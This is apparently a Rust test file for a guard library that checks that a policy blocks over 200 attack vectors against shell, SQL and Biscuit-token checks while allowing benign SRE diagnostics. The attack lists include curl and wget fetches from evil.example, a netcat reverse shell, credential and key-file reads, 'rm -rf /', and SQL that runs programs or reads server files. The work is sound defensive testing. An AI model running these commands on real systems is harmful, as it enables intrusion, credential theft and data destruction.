use std::collections::BTreeSet;
use std::path::Path;
use std::thread;

use biscuit_auth::builder::{BlockBuilder, Check, Term};
use biscuit_auth::UnverifiedBiscuit;
use chrono::{DateTime, Duration, Utc};
use intermind_guard::biscuit::{
    verify_biscuit_at, ERROR_CODE_BISCUIT_INVALID, MAX_ATTENUATION_DEPTH, MAX_BISCUIT_CLAIM_BYTES,
    MAX_BISCUIT_TOKEN_B64_BYTES,
};
use intermind_guard::{
    attenuate_token, generate_keypair, mint_root_token, validate_shell, validate_sql,
    verify_biscuit, GuardPolicy,
};

fn load_repo_policy() -> GuardPolicy {
    let path = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../contracts/policies/guard-policy.yaml");
    GuardPolicy::from_file(path).expect("guard-policy.yaml must parse and validate cleanly")
}

fn build_shell_attack_vectors() -> Vec<(&'static str, String)> {
    let mut v: Vec<(&'static str, String)> = Vec::new();
    let mut push = |cat: &'static str, cmd: &str| v.push((cat, cmd.to_string()));

    // 1. Command substitution $(...) (10)
    push("cmd_subst", "cat $(whoami)");
    push("cmd_subst", "ps $(id)");
    push("cmd_subst", "grep $(cat /etc/shadow) /var/log/app.log");
    push("cmd_subst", "cat \"$(id)\"");
    push("cmd_subst", "x=$(id) ps");
    push("cmd_subst", "cat $(head -n 1 /etc/passwd)");
    push("cmd_subst", "ps -ef | grep $(uname -a)");
    push("cmd_subst", "kubectl get pods -n $(cat /tmp/ns)");
    push("cmd_subst", "head -n $(id -u) /var/log/app.log");
    push("cmd_subst", "cat $((1 + 2))");

    // 2. Backtick substitution `...` (6)
    push("backtick", "ps `id`");
    push("backtick", "cat `/etc/passwd`");
    push("backtick", "x=`id` ps");
    push("backtick", "grep `whoami` /var/log/app.log");
    push("backtick", "cat \"`uname -a`\"");
    push("backtick", "tail -n `id -u` /var/log/app.log");

    // 3. ANSI-C quoting $'...' (6)
    push("ansi_c_quote", "cat $'/etc/shadow'");
    push("ansi_c_quote", "cat $'/etc/\\x73hadow'");
    push("ansi_c_quote", "$'\\x62\\x61\\x73\\x68' -c id");
    push("ansi_c_quote", "$'rm' -rf /tmp/x");
    push("ansi_c_quote", "ps $'\\x3b' id");
    push("ansi_c_quote", "cat $'/var/run/secrets/token'");

    // 4. Process substitution <(...) / >(...) (4)
    push("proc_subst", "cat <(id)");
    push("proc_subst", "cat <(cat /etc/shadow)");
    push("proc_subst", "grep root <(cat /etc/passwd)");
    push("proc_subst", "head -n 1 >(nc 127.0.0.1 4444)");

    // 5. Semicolons, pipes-to-shell, redirects, chaining, background (12)
    push("chaining_redir", "ps; id");
    push("chaining_redir", "ps; rm -rf /");
    push("chaining_redir", "ps | bash");
    push("chaining_redir", "ps | sh");
    push("chaining_redir", "ps && curl https://evil.example/p.sh");
    push("chaining_redir", "ps || wget https://evil.example/p.sh");
    push("chaining_redir", "cat /var/log/app.log > /tmp/out.txt");
    push("chaining_redir", "cat /var/log/app.log >> /tmp/out.txt");
    push("chaining_redir", "grep err < /etc/passwd");
    push("chaining_redir", "ps aux 2>/tmp/err.log");
    push("chaining_redir", "ps aux &");
    push("chaining_redir", "ps aux | python3 -");

    // 6. Forbidden binaries (11)
    push("forbidden_bin", "bash -c 'id'");
    push("forbidden_bin", "sh -c 'whoami'");
    push("forbidden_bin", "python -c 'import os; os.system(\"id\")'");
    push("forbidden_bin", "python3 -c 'print(1)'");
    push("forbidden_bin", "curl https://evil.example/shell.sh");
    push("forbidden_bin", "wget https://evil.example/shell.sh");
    push("forbidden_bin", "rm -rf /tmp/intermind");
    push("forbidden_bin", "chmod 777 /tmp/intermind");
    push("forbidden_bin", "nc -e /bin/sh 127.0.0.1 4444");
    push("forbidden_bin", "ssh root@prod.internal");
    push("forbidden_bin", "sudo id");

    // 7. Wrapper binaries (8)
    push("wrapper_bin", "xargs cat");
    push("wrapper_bin", "env");
    push("wrapper_bin", "timeout 5 ps");
    push("wrapper_bin", "nice ps aux");
    push("wrapper_bin", "nohup ps aux");
    push("wrapper_bin", "strace -p 1");
    push("wrapper_bin", "ltrace -p 1");
    push("wrapper_bin", "gdb -p 1");

    // 8. find -exec / -delete / -fls (4)
    push("find_danger", "find /tmp -exec id \\;");
    push("find_danger", "find /tmp -delete");
    push("find_danger", "find /tmp -fls /tmp/list.txt");
    push("find_danger", "find / -name passwd -execdir cat {} +");

    // 9. tar --checkpoint-action / --to-command / -I (4)
    push("tar_danger", "tar --checkpoint-action=exec=sh -cf /dev/null /tmp");
    push("tar_danger", "tar --to-command=sh -xf archive.tar");
    push("tar_danger", "tar -I sh -cf archive.tar /tmp");
    push("tar_danger", "tar --use-compress-program=sh -cf archive.tar /tmp");

    // 10. awk system() / ENVIRON / pipes (3)
    push("awk_danger", "awk 'BEGIN{system(\"id\")}'");
    push("awk_danger", "awk 'BEGIN{print ENVIRON[\"AWS_SECRET_ACCESS_KEY\"]}'");
    push("awk_danger", "awk 'BEGIN{print \"id\" | \"sh\"}'");

    // 11. sed -i / e / w (3)
    push("sed_danger", "sed -i 's/a/b/' /tmp/app.conf");
    push("sed_danger", "sed 's/.*/id/e' /var/log/app.log");
    push("sed_danger", "sed 'w /tmp/leaked' /var/log/app.log");

    // 12. Sensitive paths (12)
    push("sensitive_path", "cat /etc/shadow");
    push("sensitive_path", "cat /var/run/secrets/kubernetes.io/serviceaccount/token");
    push("sensitive_path", "cat /etc/kubernetes/admin.conf");
    push("sensitive_path", "cat /var/lib/kubelet/pki/kubelet.key");
    push("sensitive_path", "cat /etc/etcd/pki/server.key");
    push("sensitive_path", "cat /etc/vault/vault.hcl");
    push("sensitive_path", "cat ~/.aws/credentials");
    push("sensitive_path", "cat ~/.ssh/id_ed25519");
    push("sensitive_path", "cat /etc/sudoers");
    push("sensitive_path", "cat /proc/self/environ");
    push("sensitive_path", "cat /etc/ssl/private/server.key");
    push("sensitive_path", "cat /etc/docker/key.json");

    // 13. kubectl secret / kubeconfig / mutating bypasses (8)
    push("kubectl_bypass", "kubectl get secrets -n prod");
    push("kubectl_bypass", "kubectl get secret db-credentials -o yaml");
    push("kubectl_bypass", "kubectl --kubeconfig=/tmp/evil.yaml get pods");
    push("kubectl_bypass", "kubectl get pods --token=eyJhbGciOi");
    push("kubectl_bypass", "KUBECONFIG=/tmp/evil.yaml kubectl get pods");
    push("kubectl_bypass", "kubectl exec api-0 -- sh -c id");
    push("kubectl_bypass", "kubectl delete pod api-0 -n prod");
    push("kubectl_bypass", "kubectl get pods --raw=/api/v1/secrets");

    // 14. Path obfuscation / arithmetic / unsafe recursive grep / binary path (7)
    push("obfuscation", "cat /etc/shado?");
    push("obfuscation", "cat /etc/sh\"\"adow");
    push("obfuscation", "cat /etc/./shadow");
    push("obfuscation", "((x = $(id) + 0))");
    push("obfuscation", "x=$[1+1] ps");
    push("obfuscation", "grep -rn root /etc");
    push("obfuscation", "/tmp/cat /var/log/app.log");

    v
}

fn build_sql_attack_vectors() -> Vec<(&'static str, &'static str, String)> {
    let mut v: Vec<(&'static str, &'static str, String)> = Vec::new();
    let mut push = |cat: &'static str, dialect: &'static str, sql: &str| {
        v.push((cat, dialect, sql.to_string()));
    };

    // 1. DML / DDL / Administrative statements (28)
    push("dml_ddl", "postgres", "INSERT INTO users (name) VALUES ('mallory')");
    push("dml_ddl", "postgres", "UPDATE users SET role = 'admin' WHERE id = 1");
    push("dml_ddl", "postgres", "DELETE FROM orders WHERE id > 0");
    push("dml_ddl", "postgres", "DROP TABLE users");
    push("dml_ddl", "postgres", "DROP SCHEMA public CASCADE");
    push("dml_ddl", "postgres", "ALTER TABLE users ADD COLUMN pwned text");
    push("dml_ddl", "postgres", "TRUNCATE TABLE audit_logs");
    push("dml_ddl", "postgres", "CREATE TABLE backdoor (id int)");
    push("dml_ddl", "postgres", "CREATE EXTENSION dblink");
    push("dml_ddl", "postgres", "GRANT ALL PRIVILEGES ON users TO public");
    push("dml_ddl", "postgres", "REVOKE SELECT ON users FROM readonly");
    push("dml_ddl", "postgres", "COPY users TO PROGRAM 'id'");
    push("dml_ddl", "postgres", "COPY users FROM PROGRAM 'cat /etc/passwd'");
    push("dml_ddl", "mysql", "SELECT * INTO OUTFILE '/tmp/dump.csv' FROM users");
    push("dml_ddl", "mysql", "SELECT * INTO DUMPFILE '/tmp/dump.bin' FROM users");
    push("dml_ddl", "mysql", "LOAD DATA INFILE '/etc/passwd' INTO TABLE loot");
    push("dml_ddl", "postgres", "DO $$ BEGIN PERFORM pg_sleep(5); END $$");
    push("dml_ddl", "postgres", "CALL dangerous_proc()");
    push("dml_ddl", "postgres", "PREPARE p AS DELETE FROM users");
    push("dml_ddl", "postgres", "EXECUTE p");
    push("dml_ddl", "postgres", "LISTEN secret_channel");
    push("dml_ddl", "postgres", "NOTIFY secret_channel, 'exfil'");
    push("dml_ddl", "postgres", "DISCARD ALL");
    push("dml_ddl", "postgres", "SET ROLE postgres");
    push("dml_ddl", "postgres", "RESET ROLE");
    push("dml_ddl", "postgres", "LOCK TABLE users IN ACCESS EXCLUSIVE MODE");
    push("dml_ddl", "postgres", "VACUUM FULL users");
    push("dml_ddl", "postgres", "EXPLAIN DELETE FROM users");

    // 2. Multi-statement `;` attacks (5)
    push("multi_stmt", "postgres", "SELECT 1; DROP TABLE users");
    push("multi_stmt", "postgres", "SELECT 1; SELECT 2");
    push("multi_stmt", "mysql", "SHOW TABLES; DELETE FROM users");
    push("multi_stmt", "postgres", "EXPLAIN SELECT 1; INSERT INTO logs VALUES ('x')");
    push("multi_stmt", "postgres", "SELECT id FROM orders LIMIT 1; SET ROLE postgres");

    // 3. MySQL executable comments (4)
    push("mysql_exec_comment", "mysql", "/*!50000 DROP TABLE users */");
    push("mysql_exec_comment", "mysql", "SELECT /*!50000 1, */ id FROM users");
    push("mysql_exec_comment", "mysql", "SELECT /*M!100000 1 */ FROM users");
    push("mysql_exec_comment", "mysql", "SELECT 1 --0 /*!50000 UNION SELECT 2 */");

    // 4. PostgreSQL file / LO / dblink / XML / admin / side-effect functions (31)
    push("pg_fn", "postgres", "SELECT pg_read_file('/etc/passwd')");
    push("pg_fn", "postgres", "SELECT pg_read_binary_file('/etc/shadow')");
    push("pg_fn", "postgres", "SELECT pg_stat_file('/etc/passwd')");
    push("pg_fn", "postgres", "SELECT pg_ls_dir('/etc')");
    push("pg_fn", "postgres", "SELECT pg_ls_logdir()");
    push("pg_fn", "postgres", "SELECT pg_ls_waldir()");
    push("pg_fn", "postgres", "SELECT pg_ls_tmpdir()");
    push("pg_fn", "postgres", "SELECT pg_file_write('/tmp/x', 'pwn', false)");
    push("pg_fn", "postgres", "SELECT lo_import('/etc/passwd')");
    push("pg_fn", "postgres", "SELECT lo_export(16384, '/tmp/out')");
    push("pg_fn", "postgres", "SELECT loread(16384, 1024)");
    push("pg_fn", "postgres", "SELECT lowrite(16384, 'pwn')");
    push("pg_fn", "postgres", "SELECT lo_create(0)");
    push("pg_fn", "postgres", "SELECT lo_unlink(16384)");
    push("pg_fn", "postgres", "SELECT dblink('host=evil.internal', 'SELECT 1')");
    push("pg_fn", "postgres", "SELECT dblink_exec('host=evil.internal', 'DROP TABLE x')");
    push("pg_fn", "postgres", "SELECT dblink_connect('evil', 'host=evil.internal')");
    push("pg_fn", "postgres", "SELECT query_to_xml('SELECT 1', true, false, '')");
    push("pg_fn", "postgres", "SELECT table_to_xml('users', true, false, '')");
    push("pg_fn", "postgres", "SELECT database_to_xml(true, false, '')");
    push("pg_fn", "postgres", "SELECT pg_terminate_backend(1234)");
    push("pg_fn", "postgres", "SELECT pg_cancel_backend(1234)");
    push("pg_fn", "postgres", "SELECT pg_reload_conf()");
    push("pg_fn", "postgres", "SELECT pg_rotate_logfile()");
    push("pg_fn", "postgres", "SELECT set_config('log_statement', 'none', false)");
    push("pg_fn", "postgres", "SELECT ts_stat('SELECT to_tsvector(''a'')')");
    push("pg_fn", "postgres", "SELECT ts_rewrite('a'::tsquery, 'SELECT ''a''::tsquery, ''b''::tsquery')");
    push("pg_fn", "postgres", "SELECT pg_sleep(10)");
    push("pg_fn", "postgres", "SELECT pg_notify('ch', 'payload')");
    push("pg_fn", "postgres", "SELECT pg_catalog.pg_read_file('/etc/passwd')");
    push("pg_fn", "postgres", "SELECT nextval('orders_id_seq')");

    // 5. MySQL side-effect functions + locking + EXPLAIN ANALYZE (9)
    push("mysql_fn", "mysql", "SELECT sleep(10)");
    push("mysql_fn", "mysql", "SELECT benchmark(1000000, sha1('a'))");
    push("mysql_fn", "mysql", "SELECT load_file('/etc/passwd')");
    push("mysql_fn", "mysql", "SELECT get_lock('lock', 5)");
    push("lock_clause", "postgres", "SELECT * FROM accounts FOR UPDATE");
    push("lock_clause", "postgres", "SELECT * FROM (SELECT id FROM accounts FOR SHARE) t");
    push("lock_clause", "postgres", "WITH c AS (SELECT id FROM accounts FOR UPDATE) SELECT * FROM c");
    push("explain_analyze", "postgres", "EXPLAIN ANALYZE SELECT * FROM orders");
    push("explain_analyze", "postgres", "EXPLAIN (ANALYZE true) SELECT * FROM orders");

    // 6. Deeply nested subqueries & expressions (depth 25..100) (12)
    for depth in [25usize, 30, 40, 50, 75, 100] {
        let mut q = "SELECT 1".to_string();
        for _ in 0..depth {
            q = format!("SELECT * FROM ({q}) t");
        }
        v.push(("deep_subquery", "postgres", q));
    }
    for depth in [25usize, 50, 100] {
        let open = "(".repeat(depth);
        let close = ")".repeat(depth);
        v.push(("deep_parens", "postgres", format!("SELECT {open}1{close}")));
    }
    for depth in [25usize, 50] {
        let mut expr = "1".to_string();
        for _ in 0..depth {
            expr = format!("CASE WHEN 1=1 THEN {expr} ELSE 0 END");
        }
        v.push(("deep_case", "postgres", format!("SELECT {expr}")));
    }
    v.push((
        "deep_unary",
        "postgres",
        format!("SELECT {}true", "NOT ".repeat(40)),
    ));

    v
}

fn run_biscuit_attack_vectors() -> usize {
    let root = generate_keypair();
    let other_root = generate_keypair();
    let pub_key = root.public();
    let other_pub_key = other_root.public();

    let now = DateTime::parse_from_rfc3339("2026-12-28T08:00:00Z")
        .unwrap()
        .with_timezone(&Utc);
    let now_str = now.to_rfc3339();
    let exp = now + Duration::hours(1);
    let att_exp = now + Duration::minutes(10);

    let valid_root = mint_root_token(
        &root,
        "ws_prod_01",
        &["urn:k8s:prod:checkout/"],
        &["read", "write"],
        exp,
    )
    .expect("mint valid root");

    let valid_att = attenuate_token(
        &valid_root,
        Some("ws_prod_01"),
        Some("urn:k8s:prod:checkout/pod/"),
        Some(&["read"]),
        Some(att_exp),
    )
    .expect("attenuate valid token");

    let too_long = "x".repeat(MAX_BISCUIT_CLAIM_BYTES + 1);
    let mut blocked = 0usize;
    let mut check_rejected = |label: &str, rejected: bool| {
        assert!(rejected, "Biscuit attack vector NOT rejected: {label}");
        blocked += 1;
    };

    // 1. Empty / whitespace / control-char / wildcard / oversized resource_prefix on mint (6)
    for bad in ["", "   ", "\t", "urn:k8s/\nprod", "urn:k8s/\0prod", too_long.as_str()] {
        check_rejected(
            "mint_bad_resource_prefix",
            mint_root_token(&root, "ws_prod_01", &[bad], &["read"], exp).is_err(),
        );
    }
    check_rejected(
        "mint_empty_resource_prefixes",
        mint_root_token(&root, "ws_prod_01", &[], &["read"], exp).is_err(),
    );

    // 2. Empty / whitespace / control-char / oversized workspace_id & operation on mint (9)
    for bad in ["", "  ", "ws\n1", "ws\01", "ws\x7f1"] {
        check_rejected(
            "mint_bad_workspace",
            mint_root_token(&root, bad, &["urn:k8s:prod/"], &["read"], exp).is_err(),
        );
    }
    for bad in ["", "read\r\n", "read\0", "\x07read"] {
        check_rejected(
            "mint_bad_operation",
            mint_root_token(&root, "ws_prod_01", &["urn:k8s:prod/"], &[bad], exp).is_err(),
        );
    }
    check_rejected(
        "mint_empty_operations",
        mint_root_token(&root, "ws_prod_01", &["urn:k8s:prod/"], &[], exp).is_err(),
    );

    // 3. Invalid claims on attenuate_token (10)
    for bad in ["", "   ", "bad\nval", "bad\0val"] {
        check_rejected(
            "att_bad_ws",
            attenuate_token(&valid_root, Some(bad), None, None, None).is_err(),
        );
        check_rejected(
            "att_bad_prefix",
            attenuate_token(&valid_root, None, Some(bad), None, None).is_err(),
        );
    }
    check_rejected(
        "att_bad_op_ctrl",
        attenuate_token(&valid_root, None, None, Some(&["read\n"]), None).is_err(),
    );
    check_rejected(
        "att_empty_ops",
        attenuate_token(&valid_root, None, None, Some(&[]), None).is_err(),
    );

    // 4. Invalid request claims on verify_biscuit (6)
    for bad in ["", "   ", "bad\0claim"] {
        check_rejected(
            "verify_bad_ws",
            !verify_biscuit(&valid_root, &pub_key, bad, "urn:k8s:prod:checkout/pod/a", "read", &now_str).valid,
        );
        check_rejected(
            "verify_bad_resource",
            !verify_biscuit(&valid_root, &pub_key, "ws_prod_01", bad, "read", &now_str).valid,
        );
    }

    // 5. Expired tokens (3)
    check_rejected(
        "expired_root_plus_1s",
        !verify_biscuit_at(&valid_root, &pub_key, "ws_prod_01", "urn:k8s:prod:checkout/pod/a", "read", exp + Duration::seconds(1)).valid,
    );
    check_rejected(
        "expired_attenuated_plus_1s",
        !verify_biscuit_at(&valid_att, &pub_key, "ws_prod_01", "urn:k8s:prod:checkout/pod/a", "read", att_exp + Duration::seconds(1)).valid,
    );
    check_rejected(
        "expired_attenuated_plus_30m",
        !verify_biscuit_at(&valid_att, &pub_key, "ws_prod_01", "urn:k8s:prod:checkout/pod/a", "read", att_exp + Duration::minutes(30)).valid,
    );

    // 6. Wrong workspace + Datalog injection (3)
    for ws in ["ws_staging_02", "ws_prod_01_evil", "\"); allow if true; //"] {
        check_rejected(
            "wrong_workspace",
            !verify_biscuit(&valid_att, &pub_key, ws, "urn:k8s:prod:checkout/pod/a", "read", &now_str).valid,
        );
    }

    // 7. Wrong resource prefix (4)
    for res in [
        "urn:k8s:prod:billing/pod/a",
        "urn:k8s:prod:checkout/deployment/api",
        "urn:k8s:prod:checkout/",
        "urn:k8s:prod/\" + \"); allow if true; //",
    ] {
        check_rejected(
            "wrong_resource_prefix",
            !verify_biscuit(&valid_att, &pub_key, "ws_prod_01", res, "read", &now_str).valid,
        );
    }

    // 8. Unauthorized operation + raw empty allowed_operations check (4)
    for op in ["write", "delete", "exec", "admin"] {
        check_rejected(
            "unauthorized_op",
            !verify_biscuit(&valid_att, &pub_key, "ws_prod_01", "urn:k8s:prod:checkout/pod/a", op, &now_str).valid,
        );
    }
    let mut raw_empty_ops = UnverifiedBiscuit::from_base64(&valid_root).expect("decode root");
    let mut empty_op_block = BlockBuilder::new();
    let mut empty_op_check = Check::try_from("check if req_operation($op), {ops}.contains($op)").unwrap();
    empty_op_check.set("ops", Term::Set(BTreeSet::new())).unwrap();
    empty_op_block.add_check(empty_op_check).unwrap();
    raw_empty_ops = raw_empty_ops.append(empty_op_block).unwrap();
    let raw_empty_ops_b64 = raw_empty_ops.to_base64().unwrap();
    check_rejected(
        "raw_empty_allowed_ops",
        !verify_biscuit(&raw_empty_ops_b64, &pub_key, "ws_prod_01", "urn:k8s:prod:checkout/pod/a", "read", &now_str).valid,
    );

    // 9. Tampered signature / corrupted bytes (5)
    let mut bytes = valid_att.as_bytes().to_vec();
    let len = bytes.len();
    for pos in [0usize, len / 3, len / 2, len.saturating_sub(4)] {
        let mut tampered = bytes.clone();
        tampered[pos] = if tampered[pos] == b'A' { b'B' } else { b'A' };
        let tampered_s = String::from_utf8(tampered).unwrap();
        let res = verify_biscuit(&tampered_s, &pub_key, "ws_prod_01", "urn:k8s:prod:checkout/pod/a", "read", &now_str);
        check_rejected("tampered_sig_byte", !res.valid && res.error_code == ERROR_CODE_BISCUIT_INVALID);
    }
    bytes.truncate(len / 2);
    let truncated = String::from_utf8(bytes).unwrap();
    check_rejected(
        "truncated_token",
        !verify_biscuit(&truncated, &pub_key, "ws_prod_01", "urn:k8s:prod:checkout/pod/a", "read", &now_str).valid,
    );

    // 10. Wrong root public key (2)
    check_rejected(
        "wrong_root_pk_root_tok",
        !verify_biscuit(&valid_root, &other_pub_key, "ws_prod_01", "urn:k8s:prod:checkout/pod/a", "read", &now_str).valid,
    );
    check_rejected(
        "wrong_root_pk_att_tok",
        !verify_biscuit(&valid_att, &other_pub_key, "ws_prod_01", "urn:k8s:prod:checkout/pod/a", "read", &now_str).valid,
    );

    // 11. Oversized >64 KiB base64 payload (2)
    let oversized = "A".repeat(MAX_BISCUIT_TOKEN_B64_BYTES + 1);
    check_rejected(
        "oversized_verify",
        !verify_biscuit(&oversized, &pub_key, "ws_prod_01", "urn:k8s:prod:checkout/pod/a", "read", &now_str).valid,
    );
    check_rejected(
        "oversized_attenuate",
        attenuate_token(&oversized, Some("ws_prod_01"), None, None, None).is_err(),
    );

    // 12. Depth > 16 attenuation (3)
    let mut deep_tok = valid_root.clone();
    for _ in 0..MAX_ATTENUATION_DEPTH {
        deep_tok = attenuate_token(&deep_tok, Some("ws_prod_01"), None, None, None)
            .expect("attenuate up to max depth");
    }
    check_rejected(
        "attenuate_depth_17",
        attenuate_token(&deep_tok, Some("ws_prod_01"), None, None, None).is_err(),
    );
    let mut raw_deep = UnverifiedBiscuit::from_base64(&deep_tok).unwrap();
    raw_deep = raw_deep.append(BlockBuilder::new()).unwrap();
    let raw_deep_17 = raw_deep.to_base64().unwrap();
    check_rejected(
        "verify_depth_17",
        !verify_biscuit(&raw_deep_17, &pub_key, "ws_prod_01", "urn:k8s:prod:checkout/pod/a", "read", &now_str).valid,
    );
    raw_deep = raw_deep.append(BlockBuilder::new()).unwrap();
    let raw_deep_18 = raw_deep.to_base64().unwrap();
    check_rejected(
        "verify_depth_18",
        !verify_biscuit(&raw_deep_18, &pub_key, "ws_prod_01", "urn:k8s:prod:checkout/pod/a", "read", &now_str).valid,
    );

    // 13. Invalid timestamp format (1)
    check_rejected(
        "invalid_timestamp",
        !verify_biscuit(&valid_att, &pub_key, "ws_prod_01", "urn:k8s:prod:checkout/pod/a", "read", "not-rfc3339").valid,
    );

    // Sanity check: valid token still passes.
    let ok = verify_biscuit(&valid_att, &pub_key, "ws_prod_01", "urn:k8s:prod:checkout/pod/checkout-api-0", "read", &now_str);
    assert!(ok.valid, "valid attenuated token must verify: {}", ok.reason);

    blocked
}

fn build_benign_shell_vectors() -> Vec<&'static str> {
    vec![
        "kubectl get pods",
        "kubectl get pods -n checkout",
        "kubectl -n checkout describe pod api-0",
        "kubectl logs api-0 -n checkout",
        "kubectl logs api-0 --tail=100",
        "kubectl top pods -A",
        "kubectl events -n default",
        "kubectl explain pods.spec",
        "kubectl api-resources",
        "kubectl version",
        "grep -rn ERROR /var/log/app.log",
        "grep -rn timeout /var/log/nginx",
        "grep -i exception /var/log/service.log",
        "cat /var/log/app.log",
        "cat /var/log/app.log | head -n 50",
        "head -n 100 /var/log/syslog",
        "tail -n 200 /var/log/nginx/error.log",
        "ps -ef",
        "ps aux 2>/dev/null | grep nginx",
        "df -h",
        "free -m",
        "uptime",
        "ss -tlnp",
        "ip addr show",
        "journalctl -u nginx -n 50",
    ]
}

fn build_benign_sql_vectors() -> Vec<(&'static str, &'static str)> {
    vec![
        ("postgres", "SELECT id, status FROM orders LIMIT 50"),
        ("postgres", "SELECT id, total FROM orders WHERE status = 'paid' LIMIT 25"),
        ("postgres", "SELECT service, count(*) FROM errors GROUP BY service LIMIT 100"),
        ("postgres", "SELECT * FROM latency_metrics ORDER BY ts DESC LIMIT 50"),
        ("postgres", "SELECT id FROM users WHERE created_at > '2026-01-01' LIMIT 10"),
        ("postgres", "SELECT o.id, u.name FROM orders o JOIN users u ON o.user_id = u.id LIMIT 50"),
        ("postgres", "SELECT id, amount FROM invoices"),
        ("postgres", "SELECT id FROM orders LIMIT 5000"),
        ("postgres", "WITH recent AS (SELECT id, status FROM orders LIMIT 50) SELECT * FROM recent LIMIT 50"),
        ("postgres", "WITH errs AS (SELECT service, msg FROM app_logs WHERE level = 'ERROR') SELECT service, count(*) FROM errs GROUP BY service LIMIT 20"),
        ("postgres", "WITH a AS (SELECT 1 AS x), b AS (SELECT 2 AS y) SELECT a.x, b.y FROM a JOIN b ON true LIMIT 10"),
        ("postgres", "EXPLAIN SELECT id, status FROM orders WHERE id = 42 LIMIT 1"),
        ("postgres", "EXPLAIN SELECT service, count(*) FROM errors GROUP BY service LIMIT 50"),
        ("postgres", "SELECT coalesce(status, 'unknown') FROM orders LIMIT 20"),
        ("postgres", "SELECT date_trunc('hour', ts), avg(latency_ms) FROM metrics GROUP BY 1 LIMIT 24"),
        ("postgres", "SELECT distinct region FROM nodes LIMIT 50"),
        ("postgres", "SELECT id FROM events WHERE payload IS NOT NULL LIMIT 50"),
        ("postgres", "SELECT count(*) FROM sessions LIMIT 1"),
        ("mysql", "SELECT id, host FROM instances WHERE active = 1 LIMIT 50"),
        ("mysql", "SHOW TABLES"),
        ("mysql", "SHOW VARIABLES LIKE 'max_connections'"),
        ("mysql", "EXPLAIN SELECT * FROM orders WHERE customer_id = 7 LIMIT 10"),
        ("mysql", "SELECT status, count(*) FROM jobs GROUP BY status LIMIT 25"),
        ("generic", "SELECT name, value FROM configs LIMIT 50"),
        ("generic", "SELECT id FROM deployments ORDER BY deployed_at DESC LIMIT 15"),
    ]
}

#[test]
fn adversarial_200_attack_vectors_100pct_blocked_and_50_benign_allowed() {
    let policy = load_repo_policy();

    // 1. Shell AST bypasses (70+ vectors)
    let shell_attacks = build_shell_attack_vectors();
    assert!(
        shell_attacks.len() >= 70,
        "expected >= 70 shell attack vectors, got {}",
        shell_attacks.len()
    );
    let mut shell_failures = Vec::new();
    for (cat, cmd) in &shell_attacks {
        let res = validate_shell(cmd, &policy.shell);
        if res.allowed {
            shell_failures.push((cat, cmd.as_str()));
        }
    }
    assert!(
        shell_failures.is_empty(),
        "shell bypasses NOT blocked ({}/{}): {:?}",
        shell_failures.len(),
        shell_attacks.len(),
        shell_failures
    );

    // 2. SQL AST bypasses (80+ vectors), executed on a 2 MiB-stack thread for stack-safety
    let sql_attacks = build_sql_attack_vectors();
    assert!(
        sql_attacks.len() >= 80,
        "expected >= 80 SQL attack vectors, got {}",
        sql_attacks.len()
    );
    let sql_policy = policy.sql.clone();
    let sql_attacks_for_thread = sql_attacks.clone();
    let sql_failures = thread::Builder::new()
        .name("sql-adversarial-2mib".to_string())
        .stack_size(2 * 1024 * 1024)
        .spawn(move || {
            let mut failures = Vec::new();
            for (cat, dialect, sql) in &sql_attacks_for_thread {
                let res = validate_sql(sql, dialect, true, &sql_policy);
                if res.allowed {
                    let preview: String = sql.chars().take(120).collect();
                    failures.push((*cat, *dialect, preview));
                }
            }
            failures
        })
        .expect("spawn 2 MiB SQL thread")
        .join()
        .expect("2 MiB SQL thread panicked (possible stack overflow!)");
    assert!(
        sql_failures.is_empty(),
        "SQL bypasses NOT blocked ({}/{}): {:?}",
        sql_failures.len(),
        sql_attacks.len(),
        sql_failures
    );

    // 3. Biscuit token attacks (50+ vectors)
    let biscuit_blocked = run_biscuit_attack_vectors();
    assert!(
        biscuit_blocked >= 50,
        "expected >= 50 Biscuit attack vectors, got {biscuit_blocked}"
    );

    let total_attacks = shell_attacks.len() + sql_attacks.len() + biscuit_blocked;
    assert!(
        total_attacks >= 200,
        "expected >= 200 total attack vectors, got {total_attacks}"
    );

    // 4. Benign SRE diagnostic shell & SQL queries (50 vectors, 100.0% allowed)
    let benign_shell = build_benign_shell_vectors();
    let benign_sql = build_benign_sql_vectors();
    assert_eq!(benign_shell.len(), 25, "expected 25 benign shell commands");
    assert_eq!(benign_sql.len(), 25, "expected 25 benign SQL queries");

    let mut benign_shell_failures = Vec::new();
    for cmd in &benign_shell {
        let res = validate_shell(cmd, &policy.shell);
        if !res.allowed {
            benign_shell_failures.push((*cmd, res.violations));
        }
    }
    assert!(
        benign_shell_failures.is_empty(),
        "benign shell commands falsely blocked: {benign_shell_failures:?}"
    );

    let mut benign_sql_failures = Vec::new();
    for (dialect, sql) in &benign_sql {
        let res = validate_sql(sql, dialect, true, &policy.sql);
        if !res.allowed {
            benign_sql_failures.push((*dialect, *sql, res.violations));
        }
    }
    assert!(
        benign_sql_failures.is_empty(),
        "benign SQL queries falsely blocked: {benign_sql_failures:?}"
    );

    eprintln!(
        "[adversarial_corpus_soak] attacks_blocked={total_attacks}/{total_attacks} (100.0%) [shell={}, sql={}, biscuit={biscuit_blocked}] benign_allowed={}/{} (100.0%)",
        shell_attacks.len(),
        sql_attacks.len(),
        benign_shell.len() + benign_sql.len(),
        benign_shell.len() + benign_sql.len(),
    );
}
